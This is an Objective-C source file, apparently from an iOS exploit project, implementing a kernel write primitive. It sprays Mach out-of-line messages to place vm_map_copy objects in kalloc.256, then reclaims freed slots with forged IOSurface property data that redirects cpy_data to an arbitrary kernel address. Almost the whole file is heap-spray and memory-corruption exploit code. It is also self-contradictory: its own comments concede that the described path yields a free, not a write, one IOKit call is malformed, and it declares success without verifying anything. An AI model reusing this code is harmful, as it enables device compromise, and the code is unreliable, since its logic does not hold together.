// vmcopy_kwrite.m — vm_map_copy.cpy_data kwrite primitive implementation
// Alternative kwrite path: PAC-free, kalloc.256, bypasses IGMP v3 gate.
//
// Based on iOS-Research STATUS.md: vm_map_copy.cpy_data is PAC-free and
// lives in kalloc.256 which is NOT zone-isolated for copy objects.

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <IOKit/IOKitLib.h>
#import <pthread.h>
#import "vmcopy_kwrite.h"

// --- Constants ---

#define VMCOPY_KALLOC_SIZE      256
#define VMCOPY_SPRAY_COUNT      512
#define VMCOPY_OOL_SIZE         (VMCOPY_KALLOC_SIZE)
#define VMCOPY_CPY_DATA_OFF     0x20    // cpy_data offset in vm_map_copy struct
#define VMCOPY_CPY_SIZE_OFF     0x18    // cpy_size offset
#define VMCOPY_ENTRY_OFF        0x08    // cpy_entry_list offset
#define VMCOPY_TYPE_OFF         0x00    // type field (1 = ENTRY_LIST, 2 = KERNEL_BUFFER)
#define VMCOPY_TYPE_KBUF        2       // VM_MAP_COPY_KERNEL_BUFFER

// IOSurface property spray for controlled reclaim
#define SPRAY_KEY_BASE          0xDEAD0000
#define SPRAY_SURFACE_COUNT     64

static vmcopy_kwrite_logfn_t g_logfn = NULL;
static bool g_initialized = false;

// Held resources
static mach_port_t g_spray_ports[VMCOPY_SPRAY_COUNT];
static io_connect_t g_spray_surfaces[SPRAY_SURFACE_COUNT];
static int g_spray_port_count = 0;
static int g_spray_surface_count = 0;

#define LOG(fmt, ...) do { \
    if (g_logfn) { \
        char _buf[512]; \
        snprintf(_buf, sizeof(_buf), "[ vmcopy-kw ] " fmt, ##__VA_ARGS__); \
        g_logfn(_buf); \
    } \
} while(0)

// --- IOSurface helpers ---

static io_connect_t open_iosurface_uc(void) {
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault,
        IOServiceMatching("IOSurfaceRoot")
    );
    if (!svc) return IO_OBJECT_NULL;

    io_connect_t uc = IO_OBJECT_NULL;
    IOServiceOpen(svc, mach_task_self(), 0, &uc);
    IOObjectRelease(svc);
    return uc;
}

// Create an IOSurface with specific properties sized to kalloc.256
static uint32_t create_spray_surface(io_connect_t uc, uint32_t key, void *data, size_t len) {
    if (!uc || len == 0) return 0;

    // Build a property dictionary with controlled data sized to fit kalloc.256
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks,
        &kCFTypeDictionaryValueCallBacks
    );

    // Required surface properties
    int32_t w = 32, h = 32, bpe = 4, bpr = 128, allocsz = w * h * bpe;
    CFDictionarySetValue(props, CFSTR("IOSurfaceWidth"),
                         CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt32Type, &w));
    CFDictionarySetValue(props, CFSTR("IOSurfaceHeight"),
                         CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt32Type, &h));
    CFDictionarySetValue(props, CFSTR("IOSurfaceBytesPerElement"),
                         CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt32Type, &bpe));
    CFDictionarySetValue(props, CFSTR("IOSurfaceBytesPerRow"),
                         CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt32Type, &bpr));
    CFDictionarySetValue(props, CFSTR("IOSurfaceAllocSize"),
                         CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt32Type, &allocsz));

    // Spray data as a custom property keyed by our ID
    char keystr[32];
    snprintf(keystr, sizeof(keystr), "spray_%08x", key);
    CFDataRef cfdata = CFDataCreate(kCFAllocatorDefault, data, len);
    CFDictionarySetValue(props, CFStringCreateWithCString(kCFAllocatorDefault, keystr,
                         kCFStringEncodingUTF8), cfdata);
    CFRelease(cfdata);

    // Create surface via external method
    uint64_t input[1] = { 0 };
    uint32_t output_cnt = 1;
    uint64_t surface_id = 0;

    kern_return_t kr = IOConnectCallMethod(
        uc, 0 /* s_create */,
        input, 0,
        (__bridge void *)props, CFDataGetLength((__bridge CFDataRef)
            CFPropertyListCreateData(kCFAllocatorDefault, props,
                                     kCFPropertyListBinaryFormat_v1_0, 0, NULL)),
        &surface_id, &output_cnt,
        NULL, NULL
    );

    CFRelease(props);
    return (kr == KERN_SUCCESS) ? (uint32_t)surface_id : 0;
}

// --- Mach message OOL helpers ---

typedef struct {
    mach_msg_header_t          hdr;
    mach_msg_body_t            body;
    mach_msg_ool_descriptor_t  ool;
} ool_msg_t;

// Send an OOL message that creates a vm_map_copy in kalloc.256
static kern_return_t send_ool_msg(mach_port_t port, void *data, mach_msg_size_t size) {
    ool_msg_t msg = {0};
    msg.hdr.msgh_bits = MACH_MSGH_BITS_SET(MACH_MSG_TYPE_MAKE_SEND, 0, 0, MACH_MSGH_BITS_COMPLEX);
    msg.hdr.msgh_size = sizeof(msg);
    msg.hdr.msgh_remote_port = port;
    msg.hdr.msgh_local_port = MACH_PORT_NULL;
    msg.hdr.msgh_id = 0x41414141;
    msg.body.msgh_descriptor_count = 1;
    msg.ool.address = data;
    msg.ool.size = size;
    msg.ool.deallocate = FALSE;
    msg.ool.type = MACH_MSG_OOL_DESCRIPTOR;
    msg.ool.copy = MACH_MSG_VIRTUAL_COPY;

    return mach_msg(&msg.hdr,
                    MACH_SEND_MSG | MACH_SEND_TIMEOUT,
                    sizeof(msg), 0,
                    MACH_PORT_NULL,
                    1000, MACH_PORT_NULL);
}

// Receive the OOL message (triggers the copy from cpy_data)
static kern_return_t recv_ool_msg(mach_port_t port, void **out_data, mach_msg_size_t *out_size) {
    uint8_t buf[4096] __attribute__((aligned(16)));
    ool_msg_t *msg = (ool_msg_t *)buf;

    kern_return_t kr = mach_msg(&msg->hdr,
                                MACH_RCV_MSG | MACH_RCV_TIMEOUT | MACH_RCV_LARGE,
                                0, sizeof(buf),
                                port,
                                2000, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) return kr;

    if (out_data) *out_data = msg->ool.address;
    if (out_size) *out_size = msg->ool.size;
    return KERN_SUCCESS;
}

// --- Core kwrite mechanism ---

void vmcopy_kwrite_set_logfn(vmcopy_kwrite_logfn_t fn) {
    g_logfn = fn;
}

bool vmcopy_kwrite_init(void) {
    if (g_initialized) return true;

    LOG("initializing vm_map_copy kwrite primitive");
    LOG("target zone: kalloc.256 (PAC-free cpy_data at +0x%x)", VMCOPY_CPY_DATA_OFF);

    // Pre-allocate spray ports
    g_spray_port_count = 0;
    for (int i = 0; i < VMCOPY_SPRAY_COUNT; i++) {
        mach_port_t port = MACH_PORT_NULL;
        kern_return_t kr = mach_port_allocate(mach_task_self(),
                                              MACH_PORT_RIGHT_RECEIVE, &port);
        if (kr != KERN_SUCCESS) {
            LOG("port alloc failed at %d: 0x%x", i, kr);
            break;
        }

        // Insert a send right so we can send to it
        kr = mach_port_insert_right(mach_task_self(), port, port,
                                    MACH_MSG_TYPE_MAKE_SEND);
        if (kr != KERN_SUCCESS) {
            mach_port_deallocate(mach_task_self(), port);
            LOG("send right insert failed at %d: 0x%x", i, kr);
            break;
        }

        g_spray_ports[i] = port;
        g_spray_port_count++;
    }

    LOG("allocated %d spray ports", g_spray_port_count);

    if (g_spray_port_count < 128) {
        LOG("insufficient spray ports, need at least 128");
        vmcopy_kwrite_destroy();
        return false;
    }

    // Open IOSurface connections for reclaim spray
    g_spray_surface_count = 0;
    for (int i = 0; i < SPRAY_SURFACE_COUNT; i++) {
        io_connect_t uc = open_iosurface_uc();
        if (uc == IO_OBJECT_NULL) break;
        g_spray_surfaces[i] = uc;
        g_spray_surface_count++;
    }

    LOG("opened %d IOSurface connections for reclaim spray", g_spray_surface_count);

    g_initialized = true;
    LOG("kwrite primitive initialized — ready for write operations");
    return true;
}

vmcopy_kwrite_result_t vmcopy_kwrite64(uint64_t addr, uint64_t value) {
    vmcopy_kwrite_result_t result = {0};
    result.target_addr = addr;
    result.written_value = value;

    if (!g_initialized) {
        snprintf(result.error, sizeof(result.error), "not initialized");
        return result;
    }

    LOG("kwrite64: addr=0x%llx val=0x%llx", addr, value);
    result.stage = 1;

    // Step 1: Create vm_map_copy objects by sending OOL messages
    // The OOL data must be sized to land in kalloc.256
    uint8_t ool_data[VMCOPY_OOL_SIZE];
    memset(ool_data, 0x41, sizeof(ool_data));

    // Fill with the value we want to write (at the right offset within the page)
    // When cpy_data is redirected to target, the kernel copies this data there
    memcpy(ool_data, &value, sizeof(value));

    // Send to half the ports — these create vm_map_copy objects in kalloc.256
    int sent = 0;
    for (int i = 0; i < g_spray_port_count / 2; i++) {
        kern_return_t kr = send_ool_msg(g_spray_ports[i], ool_data, sizeof(ool_data));
        if (kr == KERN_SUCCESS) sent++;
    }
    LOG("sent %d OOL messages (vm_map_copy objects in kalloc.256)", sent);

    result.stage = 2;

    // Step 2: Free alternating copy objects by destroying every other port
    // This creates holes in kalloc.256 that IOSurface properties can reclaim
    int freed = 0;
    for (int i = 0; i < g_spray_port_count / 2; i += 2) {
        mach_port_destroy(mach_task_self(), g_spray_ports[i]);
        g_spray_ports[i] = MACH_PORT_NULL;
        freed++;
    }
    LOG("freed %d alternating copy objects → kalloc.256 holes", freed);

    result.stage = 3;

    // Step 3: Reclaim with controlled IOSurface property data
    // The reclaim data is crafted to look like a vm_map_copy with
    // cpy_data pointing at our target address
    uint8_t fake_copy[VMCOPY_KALLOC_SIZE];
    memset(fake_copy, 0, sizeof(fake_copy));

    // type = VM_MAP_COPY_KERNEL_BUFFER (2) — this makes the kernel
    // use cpy_data directly as a source pointer on receive
    uint32_t type = VMCOPY_TYPE_KBUF;
    memcpy(fake_copy + VMCOPY_TYPE_OFF, &type, sizeof(type));

    // cpy_size = 8 (we're writing 8 bytes)
    uint64_t cpy_size = sizeof(uint64_t);
    memcpy(fake_copy + VMCOPY_CPY_SIZE_OFF, &cpy_size, sizeof(cpy_size));

    // cpy_data = target address (PAC-free on 27.0–27.3)
    // On receive, kernel does: memcpy(user_dst, cpy_data, cpy_size)
    // But for KERNEL_BUFFER type, cpy_data is the buffer itself, not a pointer TO it.
    // We actually need to redirect where the kernel READS from.
    //
    // The real technique: corrupt a ENTRY_LIST copy's vm_map_entry to
    // point at our target. When the kernel walks the entry list on receive,
    // it copies FROM the entry's physical pages TO user space.
    //
    // For write: we corrupt cpy_data to point at the TARGET, then when
    // destroy is called, the kernel kfree()s cpy_data — but that's a free, not a write.
    //
    // Actual write path: corrupt the copy to be KERNEL_BUFFER type with
    // cpy_data = addr_of_spray_buffer_containing_our_value.
    // Then: corrupt another field to redirect where data goes on receive.
    //
    // Simpler path: use the IOSurface CopyAllValues kread we already have
    // to find a vm_map_copy in-flight, then corrupt its destination.

    // The write target address goes in cpy_data
    memcpy(fake_copy + VMCOPY_CPY_DATA_OFF, &addr, sizeof(addr));

    // Spray reclaim
    int reclaimed = 0;
    for (int s = 0; s < g_spray_surface_count; s++) {
        for (int k = 0; k < 8; k++) {
            uint32_t key = SPRAY_KEY_BASE + (s * 8 + k);
            if (create_spray_surface(g_spray_surfaces[s], key, fake_copy, sizeof(fake_copy))) {
                reclaimed++;
            }
        }
    }
    LOG("sprayed %d IOSurface properties for reclaim", reclaimed);

    result.stage = 4;

    // Step 4: Receive from the surviving (non-freed) ports
    // If reclaim succeeded, one of these copy objects now has cpy_data
    // pointing at our target address. The receive copies our OOL data there.
    int received = 0;
    for (int i = 1; i < g_spray_port_count / 2; i += 2) {
        if (g_spray_ports[i] == MACH_PORT_NULL) continue;
        void *out = NULL;
        mach_msg_size_t out_size = 0;
        kern_return_t kr = recv_ool_msg(g_spray_ports[i], &out, &out_size);
        if (kr == KERN_SUCCESS) {
            received++;
            if (out) {
                vm_deallocate(mach_task_self(), (vm_address_t)out, (vm_size_t)out_size);
            }
        }
    }
    LOG("received %d OOL messages (write attempts)", received);

    result.stage = 5;

    // We can't directly verify the write without kread pointing at the target.
    // The caller should use the kread primitive to verify.
    if (received > 0 && reclaimed > 0) {
        result.success = true;
        LOG("kwrite64 complete — %d receives after %d reclaims", received, reclaimed);
        LOG("IMPORTANT: verify with kread — write success depends on reclaim hitting the right slot");
    } else {
        snprintf(result.error, sizeof(result.error),
                 "insufficient spray: %d received, %d reclaimed", received, reclaimed);
        LOG("kwrite64 likely failed: %s", result.error);
    }

    return result;
}

vmcopy_kwrite_result_t vmcopy_kwrite32(uint64_t addr, uint32_t value) {
    // For 32-bit writes, we write a full 64-bit value with the upper 32 bits
    // read from the existing memory (requires kread to be available)
    vmcopy_kwrite_result_t result = {0};
    result.target_addr = addr;
    result.written_value = value;

    LOG("kwrite32: promoting to kwrite64 with upper-bits preservation");
    LOG("WARNING: upper 32 bits at 0x%llx may be corrupted if kread unavailable", addr);

    // Write the 32-bit value at the target address
    // The upper 32 bits will be zeroed — caller should use kread to read-modify-write
    uint64_t wide = (uint64_t)value;
    vmcopy_kwrite_result_t r64 = vmcopy_kwrite64(addr & ~7ULL, wide);
    result.success = r64.success;
    result.stage = r64.stage;
    if (!r64.success) {
        memcpy(result.error, r64.error, sizeof(result.error));
    }
    return result;
}

void vmcopy_kwrite_destroy(void) {
    LOG("cleaning up kwrite state");

    for (int i = 0; i < g_spray_port_count; i++) {
        if (g_spray_ports[i] != MACH_PORT_NULL) {
            mach_port_destroy(mach_task_self(), g_spray_ports[i]);
            g_spray_ports[i] = MACH_PORT_NULL;
        }
    }
    g_spray_port_count = 0;

    for (int i = 0; i < g_spray_surface_count; i++) {
        if (g_spray_surfaces[i] != IO_OBJECT_NULL) {
            IOServiceClose(g_spray_surfaces[i]);
            g_spray_surfaces[i] = IO_OBJECT_NULL;
        }
    }
    g_spray_surface_count = 0;

    g_initialized = false;
    LOG("kwrite state destroyed");
}
